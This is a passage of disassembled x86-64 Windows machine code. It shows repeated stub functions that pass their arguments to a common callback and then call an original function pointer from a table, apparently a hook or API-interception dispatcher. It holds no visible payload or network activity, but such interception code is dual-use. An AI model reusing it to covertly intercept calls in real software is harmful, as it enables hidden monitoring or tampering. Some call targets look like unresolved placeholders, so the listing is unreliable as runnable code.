.L35af:
    call qword ptr [rbx + 0x130]
.L35b5:
    lea rsp, [rbp - 0x18]
.L35b9:
    pop rbx
.L35ba:
    pop r12
.L35bc:
    pop r13
.L35be:
    pop rbp
.L35bf:
    ret
.L35c0:
    mov r9, qword ptr [rbx + 0x140]
.L35c7:
    mov rdx, r13
.L35ca:
    mov rcx, r12
.L35cd:
    call .L4d
.L35d2:
    lea rsp, [rbp - 0x18]
.L35d6:
    pop rbx
.L35d7:
    pop r12
.L35d9:
    pop r13
.L35db:
    pop rbp
.L35dc:
    ret
.L35dd:
    nop
.L35de:
    nop
.L35df:
    nop
.L35e0:
    push rbp
.L35e1:
    mov rbp, rsp
.L35e4:
    push r13
.L35e6:
    mov r13, r8
.L35e9:
    push r12
.L35eb:
    mov r12, rdx
.L35ee:
    push rdi
.L35ef:
    push rsi
.L35f0:
    mov rsi, r9
.L35f3:
    push rbx
.L35f4:
    mov rbx, rcx
.L35f7:
    and rsp, 0xfffffffffffffff0
.L35fb:
    sub rsp, 0xc0
.L3602:
    mov rax, qword ptr [rcx + 0x160]
.L3609:
    mov rdi, qword ptr [rbp + 0x30]
.L360d:
    mov qword ptr [rsp + 0x60], rdx
.L3612:
    lea rdx, [rsp + 0x50]
.L3617:
    mov qword ptr [rsp + 0x50], rax
.L361c:
    mov eax, dword ptr [rbp + 0x38]
.L361f:
    mov qword ptr [rsp + 0x68], r8
.L3624:
    lea r8, [rsp + 0x4c]
.L3629:
    mov qword ptr [rsp + 0x80], rax
.L3631:
    mov eax, dword ptr [rbp + 0x40]
.L3634:
    mov dword ptr [rsp + 0x4c], 0
.L363c:
    mov qword ptr [rsp + 0x58], 6
.L3645:
    mov qword ptr [rsp + 0x70], r9
.L364a:
    mov qword ptr [rsp + 0x78], rdi
.L364f:
    mov qword ptr [rsp + 0x88], rax
.L3657:
    call .L1ec0
.L365c:
    mov edx, dword ptr [rsp + 0x4c]
.L3660:
    test edx, edx
.L3662:
    jne short .L3690
.L3664:
    movzx eax, word ptr [rbx + 0x168]
.L366b:
    test ax, ax
.L366e:
    jne short .L36a0
.L3670:
    mov eax, dword ptr [rbp + 0x40]
.L3673:
    mov r9, rdi
.L3676:
    mov r8, rsi
.L3679:
    mov rdx, r13
.L367c:
    mov rcx, r12
.L367f:
    mov dword ptr [rsp + 0x28], eax
.L3683:
    mov eax, dword ptr [rbp + 0x38]
.L3686:
    mov dword ptr [rsp + 0x20], eax
.L368a:
    call qword ptr [rbx + 0x160]
.L3690:
    lea rsp, [rbp - 0x28]
.L3694:
    pop rbx
.L3695:
    pop rsi
.L3696:
    pop rdi
.L3697:
    pop r12
.L3699:
    pop r13
.L369b:
    pop rbp
.L369c:
    ret
.L369d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L36a0:
    mov dword ptr [rsp + 0x30], eax
.L36a4:
    mov eax, dword ptr [rbp + 0x40]
.L36a7:
    mov r9, rdi
.L36aa:
    mov r8, rsi
.L36ad:
    mov rdx, qword ptr [rbx + 0x170]
.L36b4:
    mov rcx, r12
.L36b7:
    mov dword ptr [rsp + 0x28], eax
.L36bb:
    mov eax, dword ptr [rbp + 0x38]
.L36be:
    mov qword ptr [rsp + 0x38], rdx
.L36c3:
    mov rdx, r13
.L36c6:
    mov dword ptr [rsp + 0x20], eax
.L36ca:
    call .L3f
.L36cf:
    lea rsp, [rbp - 0x28]
.L36d3:
    pop rbx
.L36d4:
    pop rsi
.L36d5:
    pop rdi
.L36d6:
    pop r12
.L36d8:
    pop r13
.L36da:
    pop rbp
.L36db:
    ret
.L36dc:
    nop
.L36dd:
    nop
.L36de:
    nop
.L36df:
    nop
.L36e0:
    push rbp
.L36e1:
    xor eax, eax
.L36e3:
    mov rbp, rsp
.L36e6:
    push r15
.L36e8:
    push r14
.L36ea:
    mov r14, rdx
.L36ed:
    push r13
.L36ef:
    push r12
.L36f1:
    mov r12d, r8d
.L36f4:
    push rdi
.L36f5:
    push rsi
.L36f6:
    mov rsi, r9
.L36f9:
    push rbx
.L36fa:
    mov rbx, rcx
.L36fd:
    and rsp, 0xfffffffffffffff0
.L3701:
    sub rsp, 0xf0
.L3708:
    mov rdx, qword ptr [rcx + 0x78]
.L370c:
    cmp dword ptr [rbp + 0x48], 1
.L3710:
    mov rdi, qword ptr [rbp + 0x38]
.L3714:
    mov r13, qword ptr [rbp + 0x40]
.L3718:
    sete al
.L371b:
    lea r8, [rsp + 0x7c]
.L3720:
    mov r15, qword ptr [rbp + 0x58]
.L3724:
    mov qword ptr [rsp + 0x80], rdx
.L372c:
    shl rax, 2
.L3730:
    lea rdx, [rsp + 0x80]
.L3738:
    mov dword ptr [rsp + 0x7c], 0
.L3740:
    mov qword ptr [rsp + 0x88], 6
.L374c:
    mov qword ptr [rsp + 0x90], 0
.L3758:
    mov qword ptr [rsp + 0x98], r15
.L3760:
    mov qword ptr [rsp + 0xa0], rdi
.L3768:
    mov qword ptr [rsp + 0xa8], r13
.L3770:
    mov qword ptr [rsp + 0xb0], rax
.L3778:
    mov qword ptr [rsp + 0xb8], 0
.L3784:
    call .L1ec0
.L3789:
    mov edx, dword ptr [rsp + 0x7c]
.L378d:
    mov qword ptr [r14], rax
.L3790:
    test edx, edx
.L3792:
    je short .L37b0
.L3794:
    test rax, rax
.L3797:
    sete al
.L379a:
    movzx eax, al
.L379d:
    lea rsp, [rbp - 0x38]
.L37a1:
    pop rbx
.L37a2:
    pop rsi
.L37a3:
    pop rdi
.L37a4:
    pop r12
.L37a6:
    pop r13
.L37a8:
    pop r14
.L37aa:
    pop r15
.L37ac:
    pop rbp
.L37ad:
    ret
.L37ae:
    .byte 0x66,0x90   /* nop */
.L37b0:
    movzx eax, word ptr [rbx + 0x108]
.L37b7:
    test ax, ax
.L37ba:
    jne short .L3808
.L37bc:
    mov rax, qword ptr [rbp + 0x68]
.L37c0:
    mov qword ptr [rsp + 0x40], r15
.L37c5:
    mov r8, rsi
.L37c8:
    mov edx, r12d
.L37cb:
    mov qword ptr [rsp + 0x28], r13
.L37d0:
    mov r9, qword ptr [rbp + 0x30]
.L37d4:
    mov rcx, r14
.L37d7:
    mov qword ptr [rsp + 0x50], rax
.L37dc:
    mov rax, qword ptr [rbp + 0x60]
.L37e0:
    mov qword ptr [rsp + 0x20], rdi
.L37e5:
    mov qword ptr [rsp + 0x48], rax
.L37ea:
    mov rax, qword ptr [rbp + 0x50]
.L37ee:
    mov qword ptr [rsp + 0x38], rax
.L37f3:
    mov eax, dword ptr [rbp + 0x48]
.L37f6:
    mov dword ptr [rsp + 0x30], eax
.L37fa:
    call qword ptr [rbx + 0x100]
.L3800:
    jmp short .L379d
.L3802:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3808:
    mov dword ptr [rsp + 0x58], eax
.L380c:
    mov rax, qword ptr [rbp + 0x68]
.L3810:
    mov r8, rsi
.L3813:
    mov rcx, r14
.L3816:
    mov rdx, qword ptr [rbx + 0x110]
.L381d:
    mov r9, qword ptr [rbp + 0x30]
.L3821:
    mov qword ptr [rsp + 0x40], r15
.L3826:
    mov qword ptr [rsp + 0x50], rax
.L382b:
    mov rax, qword ptr [rbp + 0x60]
.L382f:
    mov qword ptr [rsp + 0x60], rdx
.L3834:
    mov edx, r12d
.L3837:
    mov qword ptr [rsp + 0x48], rax
.L383c:
    mov rax, qword ptr [rbp + 0x50]
.L3840:
    mov qword ptr [rsp + 0x28], r13
.L3845:
    mov qword ptr [rsp + 0x38], rax
.L384a:
    mov eax, dword ptr [rbp + 0x48]
.L384d:
    mov qword ptr [rsp + 0x20], rdi
.L3852:
    mov dword ptr [rsp + 0x30], eax
.L3856:
    call .L49
.L385b:
    jmp .L379d
.L3860:
    push rbp
.L3861:
    mov rbp, rsp
.L3864:
    push r13
.L3866:
    mov r13, r8
.L3869:
    push r12
.L386b:
    mov r12, rdx
.L386e:
    push rbx
.L386f:
    mov rbx, rcx
.L3872:
    and rsp, 0xfffffffffffffff0
.L3876:
    sub rsp, 0xa0
.L387d:
    mov rax, qword ptr [rcx + 0x88]
.L3884:
    mov qword ptr [rsp + 0x40], rdx
.L3889:
    lea rdx, [rsp + 0x30]
.L388e:
    mov qword ptr [rsp + 0x48], r8
.L3893:
    lea r8, [rsp + 0x2c]
.L3898:
    mov dword ptr [rsp + 0x2c], 0
.L38a0:
    mov qword ptr [rsp + 0x30], rax
.L38a5:
    mov qword ptr [rsp + 0x38], 2
.L38ae:
    call .L1ec0
.L38b3:
    mov edx, dword ptr [rsp + 0x2c]
.L38b7:
    xor eax, eax
.L38b9:
    test edx, edx
.L38bb:
    jne short .L38d7
.L38bd:
    movzx r8d, word ptr [rbx + 0x1c8]
.L38c5:
    test r8w, r8w
.L38c9:
    jne short .L38e8
.L38cb:
    mov rdx, r13
.L38ce:
    mov rcx, r12
.L38d1:
    call qword ptr [rbx + 0x1c0]
.L38d7:
    lea rsp, [rbp - 0x18]
.L38db:
    pop rbx
.L38dc:
    pop r12
.L38de:
    pop r13
.L38e0:
    pop rbp
.L38e1:
    ret
.L38e2:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L38e8:
    mov r9, qword ptr [rbx + 0x1d0]
.L38ef:
    mov rdx, r13
.L38f2:
    mov rcx, r12
.L38f5:
    call .L4f
.L38fa:
    lea rsp, [rbp - 0x18]
.L38fe:
    pop rbx
.L38ff:
    pop r12
.L3901:
    pop r13
.L3903:
    pop rbp
.L3904:
    ret
.L3905:
    nop
.L3906:
    nop
.L3907:
    nop
.L3908:
    nop
.L3909:
    nop
.L390a:
    nop
.L390b:
    nop
.L390c:
    nop
.L390d:
    nop
.L390e:
    nop
.L390f:
    nop
.L3910:
    push rbp
.L3911:
    mov rbp, rsp
.L3914:
    push r13
.L3916:
    mov r13d, r8d
.L3919:
    push r12
.L391b:
    mov r12, rdx
.L391e:
    push rdi
.L391f:
    push rsi
.L3920:
    mov rsi, r9
.L3923:
    push rbx
.L3924:
    mov rbx, rcx
.L3927:
    and rsp, 0xfffffffffffffff0
.L392b:
    sub rsp, 0xc0
.L3932:
    mov rax, qword ptr [rcx + 0x190]
.L3939:
    mov rdi, qword ptr [rbp + 0x30]
.L393d:
    mov qword ptr [rsp + 0x60], rdx
.L3942:
    lea rdx, [rsp + 0x50]
.L3947:
    mov qword ptr [rsp + 0x50], rax
.L394c:
    mov eax, r8d
.L394f:
    lea r8, [rsp + 0x4c]
.L3954:
    mov qword ptr [rsp + 0x68], rax
.L3959:
    mov eax, dword ptr [rbp + 0x38]
.L395c:
    mov dword ptr [rsp + 0x4c], 0
.L3964:
    mov qword ptr [rsp + 0x80], rax
.L396c:
    mov eax, dword ptr [rbp + 0x40]
.L396f:
    mov qword ptr [rsp + 0x58], 6
.L3978:
    mov qword ptr [rsp + 0x70], r9
.L397d:
    mov qword ptr [rsp + 0x78], rdi
.L3982:
    mov qword ptr [rsp + 0x88], rax
.L398a:
    call .L1ec0
.L398f:
    mov edx, dword ptr [rsp + 0x4c]
.L3993:
    test edx, edx
.L3995:
    jne short .L39c3
.L3997:
    movzx eax, word ptr [rbx + 0x198]
.L399e:
    test ax, ax
.L39a1:
    jne short .L39d0
.L39a3:
    mov eax, dword ptr [rbp + 0x40]
.L39a6:
    mov r9, rdi
.L39a9:
    mov r8, rsi
.L39ac:
    mov edx, r13d
.L39af:
    mov rcx, r12
.L39b2:
    mov dword ptr [rsp + 0x28], eax
.L39b6:
    mov eax, dword ptr [rbp + 0x38]
.L39b9:
    mov dword ptr [rsp + 0x20], eax
.L39bd:
    call qword ptr [rbx + 0x190]
.L39c3:
    lea rsp, [rbp - 0x28]
.L39c7:
    pop rbx
.L39c8:
    pop rsi
.L39c9:
    pop rdi
.L39ca:
    pop r12
.L39cc:
    pop r13
.L39ce:
    pop rbp
.L39cf:
    ret
.L39d0:
    mov dword ptr [rsp + 0x30], eax
.L39d4:
    mov eax, dword ptr [rbp + 0x40]
.L39d7:
    mov r9, rdi
.L39da:
    mov r8, rsi
.L39dd:
    mov rdx, qword ptr [rbx + 0x1a0]
.L39e4:
    mov rcx, r12
.L39e7:
    mov dword ptr [rsp + 0x28], eax
.L39eb:
    mov eax, dword ptr [rbp + 0x38]
.L39ee:
    mov qword ptr [rsp + 0x38], rdx
.L39f3:
    mov edx, r13d
.L39f6:
    mov dword ptr [rsp + 0x20], eax
.L39fa:
    call .L45
.L39ff:
    lea rsp, [rbp - 0x28]
.L3a03:
    pop rbx
.L3a04:
    pop rsi
.L3a05:
    pop rdi
.L3a06:
    pop r12
.L3a08:
    pop r13
.L3a0a:
    pop rbp
.L3a0b:
    ret
.L3a0c:
    nop
.L3a0d:
    nop
.L3a0e:
    nop
.L3a0f:
    nop
.L3a10:
    push rbp
.L3a11:
    mov rbp, rsp
.L3a14:
    push r13
.L3a16:
    mov r13, r8
.L3a19:
    push r12
.L3a1b:
    mov r12, rdx
.L3a1e:
    push rdi
.L3a1f:
    push rsi
.L3a20:
    mov rsi, r9
.L3a23:
    push rbx
.L3a24:
    mov rbx, rcx
.L3a27:
    and rsp, 0xfffffffffffffff0
.L3a2b:
    sub rsp, 0xc0
.L3a32:
    mov rax, qword ptr [rcx + 0x148]
.L3a39:
    mov rdi, qword ptr [rbp + 0x38]
.L3a3d:
    mov qword ptr [rsp + 0x60], rdx
.L3a42:
    lea rdx, [rsp + 0x50]
.L3a47:
    mov qword ptr [rsp + 0x50], rax
.L3a4c:
    mov eax, dword ptr [rbp + 0x30]
.L3a4f:
    mov qword ptr [rsp + 0x68], r8
.L3a54:
    lea r8, [rsp + 0x4c]
.L3a59:
    mov dword ptr [rsp + 0x4c], 0
.L3a61:
    mov qword ptr [rsp + 0x58], 5
.L3a6a:
    mov qword ptr [rsp + 0x70], r9
.L3a6f:
    mov qword ptr [rsp + 0x78], rax
.L3a74:
    mov qword ptr [rsp + 0x80], rdi
.L3a7c:
    call .L1ec0
.L3a81:
    mov edx, dword ptr [rsp + 0x4c]
.L3a85:
    test edx, edx
.L3a87:
    jne short .L3aad
.L3a89:
    movzx eax, word ptr [rbx + 0x150]
.L3a90:
    test ax, ax
.L3a93:
    jne short .L3ac0
.L3a95:
    mov qword ptr [rsp + 0x20], rdi
.L3a9a:
    mov r9d, dword ptr [rbp + 0x30]
.L3a9e:
    mov r8, rsi
.L3aa1:
    mov rdx, r13
.L3aa4:
    mov rcx, r12
.L3aa7:
    call qword ptr [rbx + 0x148]
.L3aad:
    lea rsp, [rbp - 0x28]
.L3ab1:
    pop rbx
.L3ab2:
    pop rsi
.L3ab3:
    pop rdi
.L3ab4:
    pop r12
.L3ab6:
    pop r13
.L3ab8:
    pop rbp
.L3ab9:
    ret
.L3aba:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3ac0:
    mov qword ptr [rsp + 0x20], rdi
.L3ac5:
    mov r9d, dword ptr [rbp + 0x30]
.L3ac9:
    mov r8, rsi
.L3acc:
    mov rcx, r12
.L3acf:
    mov rdx, qword ptr [rbx + 0x158]
.L3ad6:
    mov dword ptr [rsp + 0x28], eax
.L3ada:
    mov qword ptr [rsp + 0x30], rdx
.L3adf:
    mov rdx, r13
.L3ae2:
    call .L43
.L3ae7:
    lea rsp, [rbp - 0x28]
.L3aeb:
    pop rbx
.L3aec:
    pop rsi
.L3aed:
    pop rdi
.L3aee:
    pop r12
.L3af0:
    pop r13
.L3af2:
    pop rbp
.L3af3:
    ret
.L3af4:
    nop
.L3af5:
    nop
.L3af6:
    nop
.L3af7:
    nop
.L3af8:
    nop
.L3af9:
    nop
.L3afa:
    nop
.L3afb:
    nop
.L3afc:
    nop
.L3afd:
    nop
.L3afe:
    nop
.L3aff:
    nop
.L3b00:
    sub rsp, 0x48
.L3b04:
    movzx eax, word ptr [rcx + 0x1f8]
.L3b0b:
    mov r10, rdx
.L3b0e:
    mov edx, r8d
.L3b11:
    mov r11, qword ptr [rsp + 0x78]
.L3b16:
    mov r8, r9
.L3b19:
    mov r9d, dword ptr [rsp + 0x70]
.L3b1e:
    test ax, ax
.L3b21:
    jne short .L3b40
.L3b23:
    mov qword ptr [rsp + 0x70], r11
.L3b28:
    mov rax, qword ptr [rcx + 0x1f0]
.L3b2f:
    mov rcx, r10
.L3b32:
    add rsp, 0x48
.L3b36:
    jmp rax
.L3b38:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3b40:
    mov rcx, qword ptr [rcx + 0x200]
.L3b47:
    mov dword ptr [rsp + 0x28], eax
.L3b4b:
    mov qword ptr [rsp + 0x20], r11
.L3b50:
    mov qword ptr [rsp + 0x30], rcx
.L3b55:
    mov rcx, r10
.L3b58:
    call .L53
.L3b5d:
    add rsp, 0x48
.L3b61:
    ret
.L3b62:
    nop
.L3b63:
    nop
.L3b64:
    nop
.L3b65:
    nop
.L3b66:
    nop
.L3b67:
    nop
.L3b68:
    nop
.L3b69:
    nop
.L3b6a:
    nop
.L3b6b:
    nop
.L3b6c:
    nop
.L3b6d:
    nop
.L3b6e:
    nop
.L3b6f:
    nop
.L3b70:
    push rbp
.L3b71:
    mov rbp, rsp
.L3b74:
    push r13
.L3b76:
    mov r13, r8
.L3b79:
    push r12
.L3b7b:
    mov r12, rdx
.L3b7e:
    push rsi
.L3b7f:
    mov rsi, r9
.L3b82:
    push rbx
.L3b83:
    mov rbx, rcx
.L3b86:
    and rsp, 0xfffffffffffffff0
.L3b8a:
    sub rsp, 0xc0
.L3b91:
    mov rax, qword ptr [rcx + 0x80]
.L3b98:
    mov qword ptr [rsp + 0x60], r8
.L3b9d:
    lea r8, [rsp + 0x4c]
.L3ba2:
    mov qword ptr [rsp + 0x68], rdx
.L3ba7:
    lea rdx, [rsp + 0x50]
.L3bac:
    mov dword ptr [rsp + 0x4c], 0
.L3bb4:
    mov qword ptr [rsp + 0x50], rax
.L3bb9:
    mov qword ptr [rsp + 0x58], 3
.L3bc2:
    mov qword ptr [rsp + 0x70], r9
.L3bc7:
    call .L1ec0
.L3bcc:
    mov edx, dword ptr [rsp + 0x4c]
.L3bd0:
    xor eax, eax
.L3bd2:
    test edx, edx
.L3bd4:
    jne short .L3bfc
.L3bd6:
    movzx eax, word ptr [rbx + 0x120]
.L3bdd:
    test ax, ax
.L3be0:
    jne short .L3c10
.L3be2:
    mov eax, dword ptr [rbp + 0x38]
.L3be5:
    mov r9, qword ptr [rbp + 0x30]
.L3be9:
    mov r8, rsi
.L3bec:
    mov rdx, r13
.L3bef:
    mov rcx, r12
.L3bf2:
    mov dword ptr [rsp + 0x20], eax
.L3bf6:
    call qword ptr [rbx + 0x118]
.L3bfc:
    lea rsp, [rbp - 0x20]
.L3c00:
    pop rbx
.L3c01:
    pop rsi
.L3c02:
    pop r12
.L3c04:
    pop r13
.L3c06:
    pop rbp
.L3c07:
    ret
.L3c08:
    .byte 0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3c10:
    mov dword ptr [rsp + 0x28], eax
.L3c14:
    mov eax, dword ptr [rbp + 0x38]
.L3c17:
    mov r8, rsi
.L3c1a:
    mov rcx, r12
.L3c1d:
    mov rdx, qword ptr [rbx + 0x128]
.L3c24:
    mov r9, qword ptr [rbp + 0x30]
.L3c28:
    mov dword ptr [rsp + 0x20], eax
.L3c2c:
    mov qword ptr [rsp + 0x30], rdx
.L3c31:
    mov rdx, r13
.L3c34:
    call .L4b
.L3c39:
    lea rsp, [rbp - 0x20]
.L3c3d:
    pop rbx
.L3c3e:
    pop rsi
.L3c3f:
    pop r12
.L3c41:
    pop r13
.L3c43:
    pop rbp
.L3c44:
    ret
.L3c45:
    nop
.L3c46:
    nop
.L3c47:
    nop
.L3c48:
    nop
.L3c49:
    nop
.L3c4a:
    nop
.L3c4b:
    nop
.L3c4c:
    nop
.L3c4d:
    nop
.L3c4e:
    nop
.L3c4f:
    nop
.L3c50:
    push rbp
.L3c51:
    mov rbp, rsp
.L3c54:
    push r15
.L3c56:
    push r14
.L3c58:
    push r13
.L3c5a:
    mov r13, r8
.L3c5d:
    push r12
.L3c5f:
    mov r12, rdx
.L3c62:
    push rdi
.L3c63:
    mov rdi, r9
.L3c66:
    push rsi
.L3c67:
    push rbx
.L3c68:
    mov rbx, rcx
.L3c6b:
    and rsp, 0xfffffffffffffff0
.L3c6f:
    sub rsp, 0xe0
.L3c76:
    mov rsi, qword ptr [rbp + 0x30]
.L3c7a:
    mov r14, qword ptr [rbp + 0x50]
.L3c7e:
    mov rax, qword ptr [rcx + 0x1a8]
.L3c85:
    mov r15, qword ptr [rbp + 0x58]
.L3c89:
    mov qword ptr [rsp + 0x80], rdx
.L3c91:
    lea rdx, [rsp + 0x70]
.L3c96:
    mov qword ptr [rsp + 0x88], r8
.L3c9e:
    lea r8, [rsp + 0x6c]
.L3ca3:
    mov qword ptr [rsp + 0x70], rax
.L3ca8:
    mov rax, qword ptr [rbp + 0x38]
.L3cac:
    mov dword ptr [rsp + 0x6c], 0
.L3cb4:
    mov qword ptr [rsp + 0xa0], rax
.L3cbc:
    mov rax, qword ptr [rbp + 0x40]
.L3cc0:
    mov qword ptr [rsp + 0x78], 9
.L3cc9:
    mov qword ptr [rsp + 0xa8], rax
.L3cd1:
    mov eax, dword ptr [rbp + 0x48]
.L3cd4:
    mov qword ptr [rsp + 0x90], r9
.L3cdc:
    mov qword ptr [rsp + 0x98], rsi
.L3ce4:
    mov qword ptr [rsp + 0xb0], rax
.L3cec:
    mov qword ptr [rsp + 0xb8], r14
.L3cf4:
    mov qword ptr [rsp + 0xc0], r15
.L3cfc:
    call .L1ec0
.L3d01:
    mov edx, dword ptr [rsp + 0x6c]
.L3d05:
    test edx, edx
.L3d07:
    jne short .L3d4a
.L3d09:
    movzx eax, word ptr [rbx + 0x1b0]
.L3d10:
    test ax, ax
.L3d13:
    jne short .L3d60
.L3d15:
    mov eax, dword ptr [rbp + 0x48]
.L3d18:
    mov qword ptr [rsp + 0x40], r15
.L3d1d:
    mov r9, rsi
.L3d20:
    mov r8, rdi
.L3d23:
    mov qword ptr [rsp + 0x38], r14
.L3d28:
    mov rdx, r13
.L3d2b:
    mov rcx, r12
.L3d2e:
    mov dword ptr [rsp + 0x30], eax
.L3d32:
    mov rax, qword ptr [rbp + 0x40]
.L3d36:
    mov qword ptr [rsp + 0x28], rax
.L3d3b:
    mov rax, qword ptr [rbp + 0x38]
.L3d3f:
    mov qword ptr [rsp + 0x20], rax
.L3d44:
    call qword ptr [rbx + 0x1a8]
.L3d4a:
    lea rsp, [rbp - 0x38]
.L3d4e:
    pop rbx
.L3d4f:
    pop rsi
.L3d50:
    pop rdi
.L3d51:
    pop r12
.L3d53:
    pop r13
.L3d55:
    pop r14
.L3d57:
    pop r15
.L3d59:
    pop rbp
.L3d5a:
    ret
.L3d5b:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L3d60:
    mov dword ptr [rsp + 0x48], eax
.L3d64:
    mov eax, dword ptr [rbp + 0x48]
.L3d67:
    mov r9, rsi
.L3d6a:
    mov r8, rdi
.L3d6d:
    mov rdx, qword ptr [rbx + 0x1b8]
.L3d74:
    mov qword ptr [rsp + 0x40], r15
.L3d79:
    mov rcx, r12
.L3d7c:
    mov dword ptr [rsp + 0x30], eax
.L3d80:
    mov rax, qword ptr [rbp + 0x40]
.L3d84:
    mov qword ptr [rsp + 0x50], rdx
.L3d89:
    mov rdx, r13
.L3d8c:
    mov qword ptr [rsp + 0x28], rax
.L3d91:
    mov rax, qword ptr [rbp + 0x38]
.L3d95:
    mov qword ptr [rsp + 0x38], r14
.L3d9a:
    mov qword ptr [rsp + 0x20], rax
.L3d9f:
    call .L47
.L3da4:
    jmp short .L3d4a
.L3da6:
    nop
.L3da7:
    nop
.L3da8:
    nop
.L3da9:
    nop
.L3daa:
    nop
.L3dab:
    nop
.L3dac:
    nop
.L3dad:
    nop
.L3dae:
    nop
.L3daf:
    nop
.L3db0:
    push rbp
.L3db1:
    mov rbp, rsp
.L3db4:
    push r13
.L3db6:
    mov r13, r8
.L3db9:
    push r12
.L3dbb:
    mov r12, rdx
.L3dbe:
    push rbx
.L3dbf:
    mov rbx, rcx
.L3dc2:
    and rsp, 0xfffffffffffffff0
.L3dc6:
    sub rsp, 0xa0
.L3dcd:
    mov rax, qword ptr [rcx + 0x90]
.L3dd4:
    mov qword ptr [rsp + 0x40], rdx
.L3dd9:
    lea rdx, [rsp + 0x30]
.L3dde:
    mov qword ptr [rsp + 0x48], r8
.L3de3:
    lea r8, [rsp + 0x2c]
.L3de8:
    mov dword ptr [rsp + 0x2c], 0
.L3df0:
    mov qword ptr [rsp + 0x30], rax
.L3df5:
    mov qword ptr [rsp + 0x38], 2
.L3dfe:
    call .L1ec0
.L3e03:
    mov edx, dword ptr [rsp + 0x2c]
.L3e07:
    xor eax, eax
.L3e09:
    test edx, edx
.L3e0b:
    jne short .L3e27
.L3e0d:
    movzx r8d, word ptr [rbx + 0x1e0]
.L3e15:
    test r8w, r8w
.L3e19:
    jne short .L3e38
.L3e1b:
    mov rdx, r13
.L3e1e:
    mov rcx, r12
.L3e21:
    call qword ptr [rbx + 0x1d8]
.L3e27:
    lea rsp, [rbp - 0x18]
.L3e2b:
    pop rbx
.L3e2c:
    pop r12
.L3e2e:
    pop r13
.L3e30:
    pop rbp
.L3e31:
    ret
.L3e32:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L3e38:
    mov r9, qword ptr [rbx + 0x1e8]
.L3e3f:
    mov rdx, r13
.L3e42:
    mov rcx, r12
.L3e45:
    call .L51
.L3e4a:
    lea rsp, [rbp - 0x18]
.L3e4e:
    pop rbx
.L3e4f:
    pop r12
.L3e51:
    pop r13
.L3e53:
    pop rbp
.L3e54:
    ret
.L3e55:
    nop
.L3e56:
    nop
.L3e57:
    nop
.L3e58:
    nop
.L3e59:
    nop
.L3e5a:
    nop
.L3e5b:
    nop
.L3e5c:
    nop
.L3e5d:
    nop
.L3e5e:
    nop
.L3e5f:
    nop

/* trailing constant table: 32 bytes (all -1 / 0 pairs), kept in place for layout parity */
.Lstage_tail_data:
    .byte 0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
    .byte 0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
